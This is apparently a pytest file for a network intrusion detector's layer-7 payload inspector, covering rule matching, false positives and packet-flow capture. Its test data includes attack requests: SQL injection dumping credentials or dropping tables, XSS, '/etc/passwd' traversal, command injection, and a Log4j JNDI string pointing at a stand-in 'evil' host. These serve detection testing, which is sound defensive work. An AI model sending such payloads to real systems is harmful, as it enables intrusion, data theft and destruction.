"""L7 payload inspection (peskiza F-016/F-018): patterns, capture and pipeline wiring."""

import queue

import pytest
from scapy.layers.inet import IP, TCP
from scapy.layers.l2 import Ether
from scapy.packet import Raw

from sagedral_ml.detection.payload_inspector import PayloadInspector, merge_payload
from sagedral_ml.detection.signature_engine import SignatureResult
from sagedral_ml.features.extractor import FlowAggregator

INSPECTOR = PayloadInspector()


def _req(path, body=b"", method=b"GET", extra=b""):
    return method + b" " + path + b" HTTP/1.1\r\nHost: victim\r\n" + extra + b"\r\n" + body


@pytest.mark.parametrize("request_bytes, rule", [
    (_req(b"/item.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users--"), "L7-SQLI-001"),
    (_req(b"/login?user=admin%27%20OR%20%271%27%3D%271"), "L7-SQLI-002"),
    (_req(b"/q?id=1;%20DROP%20TABLE%20users"), "L7-SQLI-003"),
    (_req(b"/q?id=1%20AND%20SLEEP(5)"), "L7-SQLI-003"),
    (_req(b"/q?x=1%20from%20information_schema.tables"), "L7-SQLI-004"),
    (_req(b"/search?q=%3Cscript%3Ealert(1)%3C/script%3E"), "L7-XSS-001"),
    (_req(b"/c", body=b"comment=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", method=b"POST"), "L7-XSS-001"),
    (_req(b"/download?file=../../../../etc/passwd"), "L7-TRAV-001"),
    (_req(b"/ping?host=127.0.0.1;cat%20/etc/hosts"), "L7-CMDI-001"),
    (_req(b"/", extra=b"User-Agent: ${jndi:ldap://evil/a}\r\n"), "L7-LOG4J-001"),
    (_req(b"/q?id=%2531%2527%2520OR%2520%25271%2527%253D%25271"), "L7-SQLI-002"),  # double-encoded
])
def test_attack_requests_match(request_bytes, rule):
    result = INSPECTOR.inspect(request_bytes)
    assert rule in result.matched_rules, result.matched_rules


@pytest.mark.parametrize("request_bytes", [
    _req(b"/index.html"),
    _req(b"/products?id=5&sort=price&page=2&category=books"),       # &id= is a parameter
    _req(b"/news?q=tom+and+jerry+select+best+episode"),             # plain words
    _req(b"/", extra=b"Cookie: session=abc; id=42; theme=dark\r\n"),  # "; id=" cookie
    _req(b"/api/orders", body=b'{"note":"union of parts","qty":3}', method=b"POST"),
    b"\x16\x03\x01\x02\x00\x01\x00\x01\xfcunion select",                # TLS bytes, not HTTP
])
def test_benign_or_non_http_does_not_match(request_bytes):
    assert INSPECTOR.inspect(request_bytes).matched_rules == []


def test_disabled_rule_and_disabled_inspector():
    attack = _req(b"/q?id=1%20UNION%20SELECT%201")
    assert PayloadInspector(enabled=False).inspect(attack).matched is False
    assert "L7-SQLI-001" not in PayloadInspector(disabled_rules=["L7-SQLI-001"]).inspect(attack).matched_rules


def test_merge_names_webattack_first_and_raises_severity():
    sig = SignatureResult(matched=True, matched_rules=["SIG-002"], max_severity="LOW",
                          attack_types=["PortScan"], signature_score=0.25)
    merge_payload(sig, INSPECTOR.inspect(_req(b"/q?id=1%20UNION%20SELECT%201")), "HIGH")
    assert sig.attack_types[0] == "WebAttack" and sig.max_severity == "HIGH"
    assert "L7-SQLI-001" in sig.matched_rules and sig.signature_score == 0.75
    assert sig.source_reliable is True


def _pkt(src, dst, sport, dport, flags, payload=b""):
    # Serialise once (as on the wire) so IP/TCP length fields are computed;
    # explicit MACs avoid Scapy ARP lookups.
    p = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags)
    if payload:
        p = p / Raw(load=payload)
    p = Ether(bytes(p))
    p.time = 1000.0
    return p


def test_extractor_keeps_only_client_bytes_up_to_cap():
    q = queue.Queue()
    agg = FlowAggregator(q, {"payload_inspect_bytes": 32})  # request is 59 bytes
    c, s = "192.168.88.10", "192.168.20.50"
    agg.process_packet(_pkt(c, s, 40000, 80, "S"))
    agg.process_packet(_pkt(s, c, 80, 40000, "SA"))
    agg.process_packet(_pkt(c, s, 40000, 80, "PA", _req(b"/q?id=1%20UNION%20SELECT%201")))
    agg.process_packet(_pkt(s, c, 80, 40000, "PA", b"HTTP/1.1 200 OK\r\n\r\nSERVER-BODY"))
    agg.process_packet(_pkt(c, s, 40000, 80, "FA"))
    flow = q.get_nowait()
    assert flow.payload_head.startswith(b"GET /q?id=1%20UNION")
    assert len(flow.payload_head) == 32 and b"SERVER-BODY" not in flow.payload_head
    assert "payload_head" not in flow.to_feature_vector()


def test_extractor_payload_capture_can_be_disabled():
    q = queue.Queue()
    agg = FlowAggregator(q, {"payload_inspect_bytes": 0})
    agg.process_packet(_pkt("10.0.0.1", "10.0.0.2", 40001, 80, "PA", _req(b"/x")))
    agg.cleanup_timeouts(now=10_000)
    assert q.get_nowait().payload_head == b""
